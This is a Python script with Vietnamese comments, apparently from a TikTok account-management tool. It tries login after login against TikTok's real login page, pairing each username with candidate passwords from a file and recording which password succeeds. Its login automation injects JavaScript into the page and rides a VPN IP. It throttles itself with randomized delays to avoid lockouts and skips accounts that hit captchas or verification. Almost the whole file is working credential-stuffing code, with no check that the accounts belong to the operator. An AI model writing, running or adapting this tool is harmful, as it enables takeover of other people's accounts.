# -*- coding: utf-8 -*-
"""THU DANG NHAP HANG LOAT — thu danh sach mat khau cho tung tai khoan (PC, Chrome cua Tiktok Manager).

Co danh sach tai khoan + danh sach mat khau ung vien -> thu tung cap, biet mat khau nao DUNG.
Dung 1 profile Chrome TRONG (khong gan acc TikTok nao) cua app de khong dung nick that; di IP Nord cua profile do.

Chay o thu muc du an, APP Tiktok Manager phai dang mo:
  py -X utf8 scripts/thu_dang_nhap.py --acc data/acc_vao.txt --pass data/mat_khau.txt --profile 57          # CHAY THU
  py -X utf8 scripts/thu_dang_nhap.py --acc data/acc_vao.txt --pass data/mat_khau.txt --profile 57 --that   # LAM THAT

  --acc  : moi dong 1 tai khoan: "user" hoac "user|matkhau" (mat khau trong dong duoc thu TRUOC)
  --pass : moi dong 1 mat khau (ung vien them cho MOI tai khoan); dong bat dau bang # = bo qua
  --toi-da N : thu toi da N mat khau / tai khoan (mac dinh 2 — sai nhieu la TikTok khoa dang nhap)
  --nghi S   : nghi S giay giua 2 lan thu (mac dinh 25, cong ngau nhien 0-15 giay)
  --profile  : so profile TRONG dung de thu (hoac ghi so do vao data/thu_dang_nhap/profile_thu.txt)

Ket qua: data/thu_dang_nhap/ket_qua.json  {user: {trang_thai, dong, nguon, luc, ghi_chu}}
  trang_thai: ok | sai | can_nguoi | bi_chan | loi | khong_ro
  dong  = so dong cua mat khau DUNG trong tep --pass (0 = mat khau ghi ngay trong dong tai khoan)
KHONG bao gio ghi/in mat khau (man hinh, log, ket qua chi co so dong).
Gap captcha / xac minh / ma email / so dien thoai -> danh dau can_nguoi, BO tai khoan do (KHONG tu giai).
Chay tiep duoc: tai khoan da co ket qua ok / bi_chan / can_nguoi trong ket_qua.json thi bo qua.
"""
import argparse, datetime as dt, json, os, random, re, sqlite3, sys, time

sys.stdout.reconfigure(encoding="utf-8", line_buffering=True)
DAY = os.path.dirname(os.path.abspath(__file__))
GOC = os.path.dirname(DAY)
sys.path.insert(0, DAY)
sys.path.insert(0, GOC)

OUT = os.path.join(GOC, "data", "thu_dang_nhap")
KQ = os.path.join(OUT, "ket_qua.json")
LOG = os.path.join(OUT, "log.txt")
F_PROFILE = os.path.join(OUT, "profile_thu.txt")
TRANG_DN = "https://www.tiktok.com/login/phone-or-email/email"
TRANG_RA = "https://www.tiktok.com/logout"

MAY = None

# ---- JS trong trang (browser_eval) ----
JS_O = r"""(() => {
  const o = document.querySelector('input[name="username"]') || document.querySelector('input[autocomplete="username"]')
            || document.querySelector('input[type="text"]');
  const m = document.querySelector('input[type="password"]');
  return JSON.stringify({url: location.href, co_o: !!o, co_mat: !!m,
                         chu: (document.body ? document.body.innerText : '').slice(0, 1500)});
})()"""

JS_MK = r"""(() => {
  const ds = Array.from(document.querySelectorAll('a, button, div[role="button"], span, p'));
  const n = ds.find(e => /log in with password|dang nhap bang mat khau|đăng nhập bằng mật khẩu|use password/i.test(e.innerText || ''));
  if (!n) return JSON.stringify({ok: false});
  n.click();
  return JSON.stringify({ok: true});
})()"""

JS_DIEN = r"""(async () => {
  const o = document.querySelector('input[name="username"]') || document.querySelector('input[autocomplete="username"]')
            || document.querySelector('input[type="text"]');
  const m = document.querySelector('input[type="password"]');
  if (!o || !m) return JSON.stringify({ok: false, loi: 'khong thay o dang nhap', url: location.href});
  const dat = (el, v) => {
    const s = Object.getOwnPropertyDescriptor(window.HTMLInputElement.prototype, 'value').set;
    el.focus(); s.call(el, v);
    el.dispatchEvent(new Event('input', {bubbles: true}));
    el.dispatchEvent(new Event('change', {bubbles: true}));
  };
  dat(o, __NGU__); dat(m, __MAT__);
  await new Promise(r => setTimeout(r, 800));
  const nut = document.querySelector('button[data-e2e="login-button"]') || document.querySelector('button[type="submit"]');
  if (!nut) return JSON.stringify({ok: false, loi: 'khong thay nut dang nhap', url: location.href});
  nut.click();
  return JSON.stringify({ok: true, url: location.href});
})()"""

CHU_CHAN = ("too many attempts", "maximum number of attempts", "too many login attempts", "temporarily blocked",
            "try again later", "please try again later", "qua nhieu lan", "quá nhiều lần")
CHU_NGUOI = ("captcha", "verify your", "xac minh", "xác minh", "slider", "confirm your identity", "security code",
             "enter the code", "we sent", "gui ma", "gửi mã", "one-time code", "too many attempts to verify")
CHU_SAI = ("incorrect password", "wrong password", "password is incorrect", "mat khau khong dung", "mật khẩu không đúng",
           "couldn't find this account", "could not find this account", "account not found", "tai khoan khong ton tai",
           "tài khoản không tồn tại", "account doesn't exist")


def ghi_log(chu: str):
    try:
        os.makedirs(OUT, exist_ok=True)
        with open(LOG, "a", encoding="utf-8") as f:
            f.write("%s %s\n" % (dt.datetime.now().strftime("%Y-%m-%d %H:%M:%S"), chu))
    except OSError:
        pass


# ---- Doc tep vao ----
def doc_acc(tep):
    ds = []
    with open(tep, encoding="utf-8-sig") as f:
        for i, dong in enumerate(f, 1):
            dong = dong.strip()
            if not dong or dong.startswith("#"):
                continue
            phan = [x.strip() for x in dong.split("|")]
            ds.append({"user": phan[0], "mk_rieng": phan[1] if len(phan) > 1 and phan[1] else "", "dong_acc": i})
    return ds


def doc_mk(tep):
    ds = []
    with open(tep, encoding="utf-8-sig") as f:
        for i, dong in enumerate(f, 1):
            dong = dong.strip()
            if dong and not dong.startswith("#"):
                ds.append((i, dong))
    return ds


def ung_vien(ac, ds_mk, toi_da):
    ds = []
    if ac["mk_rieng"]:
        ds.append({"nguon": "trong dong tai khoan", "dong": 0, "mk": ac["mk_rieng"]})
    for dong, mk in ds_mk:
        if any(x["mk"] == mk for x in ds):
            continue
        ds.append({"nguon": "tep mat khau", "dong": dong, "mk": mk})
    return ds[:max(1, toi_da)]


# ---- Ket qua ----
def doc_kq():
    try:
        with open(KQ, encoding="utf-8") as f:
            d = json.load(f)
        return d if isinstance(d, dict) else {}
    except (OSError, ValueError):
        return {}


def ghi_kq(d):
    os.makedirs(OUT, exist_ok=True)
    tam = KQ + ".tmp"
    with open(tam, "w", encoding="utf-8") as f:
        json.dump(d, f, ensure_ascii=False, indent=1)
    os.replace(tam, KQ)


# ---- App / profile ----
def lay_may():
    try:
        from mcp import may
        return may
    except Exception as e:
        sys.exit("KHONG mo duoc Tiktok Manager (%s). Mo app roi chay lai." % type(e).__name__)


def kiem_profile(pid):
    """Profile dung de thu phai TON TAI, chua xoa va KHONG gan acc TikTok nao (tranh dung nick that)."""
    from db_app import DB
    c = sqlite3.connect("file:%s?mode=ro" % DB, uri=True)
    try:
        r = c.execute("select tiktok_account, deleted_at from profiles where id = ?", (pid,)).fetchone()
    finally:
        c.close()
    if not r or r[1]:
        sys.exit("DUNG: profile %s khong co hoac da xoa." % pid)
    try:
        u = (json.loads(r[0] or "{}").get("user") or {}).get("uniqueId") or ""
    except ValueError:
        u = "?"
    if u:
        sys.exit("DUNG: profile %s dang gan acc TikTok @%s -> chon profile TRONG (khong gan nick) de thu dang nhap." % (pid, u))


def doc_profile_tu_tep():
    if not os.path.exists(F_PROFILE):
        sys.exit("THIEU --profile (hoac ghi so profile TRONG vao %s roi chay lai)." % F_PROFILE)
    return int(open(F_PROFILE, encoding="utf-8").read().strip())


def mo_profile(pid):
    kq = MAY.json_tool("browser_open", {"profiles": [pid], "startUrl": "about:blank"}, timeout=180)
    if isinstance(kq, dict):
        for d in (kq.get("results") or []):
            if d.get("id") == pid and d.get("ok") is False and "already running" not in str(d.get("error", "")).lower():
                raise RuntimeError(str(d.get("error") or "khong mo duoc profile"))
    time.sleep(3)


def dong_profile(pid):
    try:
        MAY.json_tool("browser_close", {"profiles": [pid]}, timeout=60)
    except Exception:
        pass


# ---- Trang ----
def ev(pid, js, cho=60, cho_promise=False):
    ts = {"profile": pid, "script": js}
    if cho_promise:
        ts["awaitPromise"] = True
    kq = MAY.json_tool("browser_eval", ts, timeout=cho)
    if isinstance(kq, dict) and "value" in kq:
        kq = kq["value"]
    if isinstance(kq, str):
        try:
            return json.loads(kq)
        except ValueError:
            return {"loi": kq[:300]}
    return kq if isinstance(kq, dict) else {"loi": str(kq)[:300]}


def mo_trang(pid, url, cho=90):
    MAY.json_tool("browser_goto", {"profile": pid, "url": url, "waitUntil": "domcontentloaded"}, timeout=cho)


def cho_o_mat(pid, giay=45):
    """Cho toi khi trang co o mat khau. Chua co (form 2 buoc) -> bam 'Log in with password' roi cho tiep."""
    han = time.time() + giay
    da_bam = False
    d = {}
    while time.time() < han:
        d = ev(pid, JS_O)
        if d.get("co_mat"):
            return d
        if not da_bam and time.time() > han - giay + 12:
            da_bam = True
            ev(pid, JS_MK)
        time.sleep(2)
    return d


def dien_js(user, mk):
    return re.sub(r"__(NGU|MAT)__", lambda m: json.dumps(user if m.group(1) == "NGU" else mk), JS_DIEN)


def phan_loai(d):
    chu = (d.get("chu") or "").lower()
    url = (d.get("url") or "").lower()
    if not d.get("co_mat") and "/login" not in url and "about:blank" not in url and len(chu.strip()) >= 50:
        return "ok"
    for k in CHU_CHAN:
        if k in chu:
            return "bi_chan"
    for k in CHU_NGUOI:
        if k in chu:
            return "can_nguoi"
    for k in CHU_SAI:
        if k in chu:
            return "sai"
    return "khong_ro"


def trang_login(pid):
    """Vao trang dang nhap, tra ve True neu dang o form dang nhap (chua dang nhap nick nao)."""
    mo_trang(pid, TRANG_DN)
    d = cho_o_mat(pid, 45)
    return bool(d.get("co_mat"))


def thu_cap(pid, user, mk):
    """Thu 1 cap (user, mk). Tra ve (trang_thai, ghi_chu). KHONG bao gio tra/ in mat khau."""
    mo_trang(pid, TRANG_DN)
    d = cho_o_mat(pid, 45)
    if not d.get("co_mat"):
        return "loi", "khong thay o mat khau (url: %s)" % str(d.get("url"))[:120]
    r = ev(pid, dien_js(user, mk), cho=60, cho_promise=True)
    if not r.get("ok"):
        return "loi", str(r.get("loi") or "khong dien duoc form")[:120]
    han = time.time() + 30
    tt = "khong_ro"
    while time.time() < han:
        time.sleep(3)
        tt = phan_loai(ev(pid, JS_O))
        if tt != "khong_ro":
            break
    return tt, ""


def dang_xuat(pid):
    """Ra khoi nick vua dang nhap (de thu tai khoan ke tiep). Tra ve True neu ve lai form dang nhap."""
    mo_trang(pid, TRANG_RA)
    time.sleep(6)
    return trang_login(pid)


# ---- Chay ----
def chay(a):
    global MAY
    ds_acc = doc_acc(a.acc)
    ds_mk = doc_mk(a.pass_tep)
    if not ds_acc:
        sys.exit("Tep tai khoan rong: %s" % a.acc)
    if not ds_mk:
        sys.exit("Tep mat khau rong: %s" % a.pass_tep)
    pid = a.profile or doc_profile_tu_tep()
    kiem_profile(pid)
    print("%d tai khoan | %d mat khau ung vien | toi da %d luot/tai khoan | profile %s"
          % (len(ds_acc), len(ds_mk), a.toi_da, pid))
    if not a.that:
        for i, ac in enumerate(ds_acc, 1):
            ds = ung_vien(ac, ds_mk, a.toi_da)
            print("  %d. %s: thu %d lan%s" % (i, ac["user"], len(ds),
                                              " (mat khau rieng trong dong truoc)" if ac["mk_rieng"] else ""))
        print("CHAY THU (chua lam gi). Them --that de lam that.")
        return

    MAY = lay_may()
    os.makedirs(OUT, exist_ok=True)
    kq = doc_kq()
    mo_profile(pid)
    try:
        if not trang_login(pid):
            sys.exit("DUNG: profile %s dang dang nhap san 1 nick -> chon profile TRONG (khong gan nick)." % pid)
        for i, ac in enumerate(ds_acc, 1):
            u = ac["user"]
            cu = kq.get(u) or {}
            if cu.get("trang_thai") in ("ok", "bi_chan", "can_nguoi"):
                print("[%d/%d] %s: da co ket qua (%s) -> bo qua" % (i, len(ds_acc), u, cu["trang_thai"]))
                continue
            uvs = ung_vien(ac, ds_mk, a.toi_da)
            print("[%d/%d] %s: thu %d mat khau" % (i, len(ds_acc), u, len(uvs)), flush=True)
            for j, uv in enumerate(uvs, 1):
                tt, ghi = thu_cap(pid, u, uv["mk"])
                kq[u] = {"trang_thai": tt, "dong": uv["dong"], "nguon": uv["nguon"], "ghi_chu": ghi,
                         "luc": dt.datetime.now().isoformat(timespec="seconds")}
                ghi_kq(kq)
                da_in = "dong %s" % uv["dong"] if uv["dong"] else "trong dong tai khoan"
                if tt == "ok":
                    print("   -> DUNG: mat khau o %s" % da_in)
                    ghi_log("%s DUNG (dong %s)" % (u, uv["dong"]))
                    if not dang_xuat(pid):
                        ghi_log("%s dang xuat KHONG duoc" % u)
                        sys.exit("DUNG: dang xuat khong duoc sau khi vao duoc %s -> kiem tra profile roi chay lai." % u)
                    break
                if tt == "sai":
                    print("   -> sai (%s)" % da_in)
                    if j < len(uvs):
                        time.sleep(a.nghi + random.uniform(0, 15))
                    continue
                print("   -> %s%s" % (tt, (": " + ghi) if ghi else ""))
                ghi_log("%s %s" % (u, tt))
                break
            if i < len(ds_acc):
                time.sleep(a.nghi + random.uniform(0, 15))
        print("XONG. Ket qua: %s" % KQ)
    finally:
        dong_profile(pid)


def main():
    ap = argparse.ArgumentParser(description="Thu dang nhap hang loat bang danh sach mat khau (mac dinh CHAY THU).")
    ap.add_argument("--acc", required=True, help="tep tai khoan: moi dong user hoac user|matkhau")
    ap.add_argument("--pass", dest="pass_tep", required=True, help="tep mat khau ung vien: moi dong 1 mat khau")
    ap.add_argument("--profile", type=int, default=0, help="so profile TRONG cua Tiktok Manager dung de thu")
    ap.add_argument("--toi-da", type=int, default=2, help="toi da bao nhieu mat khau thu cho 1 tai khoan (mac dinh 2)")
    ap.add_argument("--nghi", type=int, default=25, help="nghi bao nhieu giay giua 2 lan thu (mac dinh 25)")
    ap.add_argument("--that", action="store_true", help="lam that (khong co = chi in ke hoach)")
    chay(ap.parse_args())


if __name__ == "__main__":
    main()
